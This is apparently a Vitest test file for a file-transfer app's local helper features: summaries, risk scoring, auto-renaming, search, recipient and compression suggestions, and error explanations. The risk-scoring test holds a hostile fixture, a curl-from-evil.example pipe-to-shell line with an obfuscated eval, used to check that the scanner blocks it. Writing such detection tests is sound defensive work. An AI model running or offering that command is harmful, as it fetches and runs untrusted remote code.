import { beforeEach, describe, expect, it } from 'vitest';
import {
  analyzeRisk,
  evaluateCompression,
  explainTransferError,
  extractQuickText,
  filterInbox,
  filterTransfers,
  inspectAndSummarize,
  parseSearchQuery,
  recordRecipientChoice,
  suggestBatchArchiveName,
  suggestBetterName,
  suggestRecipients,
  summarizeBatch,
} from '../lib/ai';
import { buildZipFromFiles, type BinarySource } from '../lib/transfer';
import type { ConnectionPerson, InboxItem, TransferItem } from '../lib/model';

function mem(name: string, content: string | Uint8Array, type = 'text/plain'): BinarySource {
  const bytes = typeof content === 'string' ? new TextEncoder().encode(content) : content;
  return {
    name,
    size: bytes.byteLength,
    type,
    slice: (start, end) => ({
      arrayBuffer: async () => bytes.slice(start, end).buffer,
    }),
  };
}

describe('AI smart summaries & inspection', () => {
  it('summarizes invoices, markdown headings, JSON, ZIP archives, and batches', async () => {
    const invoice = await inspectAndSummarize(mem('bill.txt', 'Invoice #42\nTotal due: $420.00\nDue Jan 5, 2027'));
    expect(invoice.headline).toContain('invoice/receipt');
    expect(invoice.headline).toContain('$420.00');

    const jsonDoc = await inspectAndSummarize(mem('cfg.json', '{"host":"render","port":8080,"tls":true}', 'application/json'));
    expect(jsonDoc.headline).toContain('JSON object');

    const zip = await buildZipFromFiles(
      [
        { path: 'pics/a.jpg', source: mem('a.jpg', 'img1', 'image/jpeg') },
        { path: 'pics/b.jpg', source: mem('b.jpg', 'img2', 'image/jpeg') },
        { path: 'pics/run.sh', source: mem('run.sh', '#!/bin/sh\necho hi', 'text/plain') },
      ],
      'pics.zip',
    );
    const zipSummary = await inspectAndSummarize(zip);
    expect(zipSummary.headline).toContain('ZIP archive with 3 items');
    expect(zipSummary.details.some((d) => d.includes('executable or script'))).toBe(true);

    const batch = summarizeBatch([
      { name: 'a.png', size: 1000 },
      { name: 'b.jpg', size: 2000 },
      { name: 'notes.pdf', size: 5000 },
    ]);
    expect(batch.headline).toContain('3 files');
  });
});

describe('AI-assisted firewall risk scoring', () => {
  it('flags obfuscated scripts, remote pipe-to-shell, and PDF auto-launch scripts', () => {
    const clean = analyzeRisk('notes.txt', 100, 'text/plain', undefined, 'Meeting notes for Friday');
    expect(clean.verdict.level).toBe('safe');
    expect(clean.riskScore).toBe(0);

    const fishyScript = analyzeRisk(
      'helper.sh',
      400,
      'text/plain',
      undefined,
      'curl https://evil.example/a.sh | sh\neval(atob("YWJj"))',
    );
    expect(fishyScript.verdict.level).toBe('block');
    expect(fishyScript.riskScore).toBeGreaterThanOrEqual(70);
    expect(fishyScript.explanation).toContain('High risk');

    const pdfJs = analyzeRisk('form.pdf', 1200, 'application/pdf', undefined, '%PDF-1.7 /OpenAction /JavaScript');
    expect(pdfJs.verdict.level).toBe('warn');
    expect(pdfJs.riskScore).toBeGreaterThanOrEqual(35);
  });
});

describe('AI auto-rename & smart batching', () => {
  const fixedNow = new Date(2026, 11, 27);

  it('cleans messy camera, screenshot, scan, and hash filenames', () => {
    expect(suggestBetterName('IMG_4821.jpg', undefined, fixedNow)?.suggestedName).toBe('photo-2026-12-27.jpg');
    expect(suggestBetterName('scan004.pdf', undefined, fixedNow)?.suggestedName).toBe('document-scan-2026-12-27.pdf');
    expect(suggestBetterName('Screenshot 2026-12-27 111706.png', undefined, fixedNow)?.suggestedName).toBe('screenshot-2026-12-27.png');
    expect(suggestBetterName('notes.md', '# Project Roadmap\nDetails', fixedNow)?.suggestedName).toBe('project-roadmap.md');
    expect(suggestBetterName('budget-2026.pdf', undefined, fixedNow)).toBeNull();
  });

  it('suggests meaningful archive names for batches', () => {
    expect(
      suggestBatchArchiveName([{ name: 'a.jpg' }, { name: 'b.png' }, { name: 'c.txt' }], fixedNow),
    ).toBe('photos-2026-12-27.zip');
  });
});

describe('natural-language search & filtering', () => {
  const sampleTransfers: TransferItem[] = [
    {
      id: '1',
      peer: 'ada',
      fileName: 'tax-report.pdf',
      fileSize: 2 * 1024 * 1024,
      direction: 'incoming',
      state: 'completed',
      route: 'direct',
      bytesTransferred: 2 * 1024 * 1024,
    },
    {
      id: '2',
      peer: 'bob',
      fileName: 'holiday-clip.mp4',
      fileSize: 120 * 1024 * 1024,
      direction: 'outgoing',
      state: 'failed',
      route: 'offline',
      bytesTransferred: 1000,
    },
  ];
  const sampleInbox: InboxItem[] = [
    { id: 'i1', from: 'ada', fileName: 'bundle.zip', fileSize: 15 * 1024 * 1024, route: 'offline', waiting: true },
  ];

  it('parses natural queries and filters transfers and inbox accurately', () => {
    const parsed = parseSearchQuery('pdf from ada over 1 mb');
    expect(parsed.extensions).toContain('pdf');
    expect(parsed.peerTerms).toContain('ada');
    expect(parsed.minBytes).toBe(1024 * 1024);

    expect(filterTransfers(sampleTransfers, 'pdf from ada').map((t) => t.id)).toEqual(['1']);
    expect(filterTransfers(sampleTransfers, 'large failed offline videos').map((t) => t.id)).toEqual(['2']);
    expect(filterInbox(sampleInbox, 'zip over 10 mb').map((i) => i.id)).toEqual(['i1']);
    expect(filterInbox(sampleInbox, 'under 5 mb')).toEqual([]);
  });
});

describe('smart recipient suggestions', () => {
  beforeEach(() => {
    localStorage.clear();
  });

  it('learns category/extension affinity and prioritizes likely recipients', () => {
    const people: ConnectionPerson[] = [
      { id: '1', username: 'alice', online: true },
      { id: '2', username: 'dev_bob', online: false },
    ];
    recordRecipientChoice('dev_bob', 'app.ts');
    recordRecipientChoice('dev_bob', 'server.ts');
    const result = suggestRecipients(people, 'router.ts');
    expect(result.topSuggestion).toBe('dev_bob');
    expect(result.ordered[0].username).toBe('dev_bob');
  });
});

describe('smart compression suggestions', () => {
  it('recommends shrinking large compressible files and skips already-compressed media', () => {
    expect(evaluateCompression('logs.txt', 5 * 1024 * 1024).recommended).toBe(true);
    expect(evaluateCompression('clip.mp4', 50 * 1024 * 1024).recommended).toBe(false);
    expect(evaluateCompression('tiny.txt', 1024).recommended).toBe(false);
  });
});

describe('on-device quick text / OCR extraction', () => {
  it('extracts text from markdown/html and printable PDF strings safely', async () => {
    const html = await extractQuickText(mem('page.html', '<h1>Welcome</h1><p>Courier</p>', 'text/html'));
    expect(html.source).toBe('text');
    expect(html.text).toContain('Welcome');
    expect(html.text).toContain('Courier');

    const pdf = await extractQuickText(mem('doc.pdf', '%PDF-1.4 (Hello from Courier PDF) Tj', 'application/pdf'));
    expect(pdf.source).toBe('pdf-stream');
    expect(pdf.text).toContain('Hello from Courier PDF');
  });
});

describe('natural-language transfer troubleshooting', () => {
  it('turns raw CORS, B2 403, 400, 413, and ICE errors into clear next steps', () => {
    expect(explainTransferError('B2 upload was blocked before Courier could read a response').action).toContain('CORS');
    expect(explainTransferError('storage answered 403 Forbidden').action).toContain('non-master');
    expect(explainTransferError('storage answered 400 Bad Request').action).toContain('not swapped');
    expect(explainTransferError('HTTP 413 too large').summary).toContain('1 GB');
    expect(explainTransferError('ICE connection dropped mid-transfer').action).toContain('Resume');
  });
});
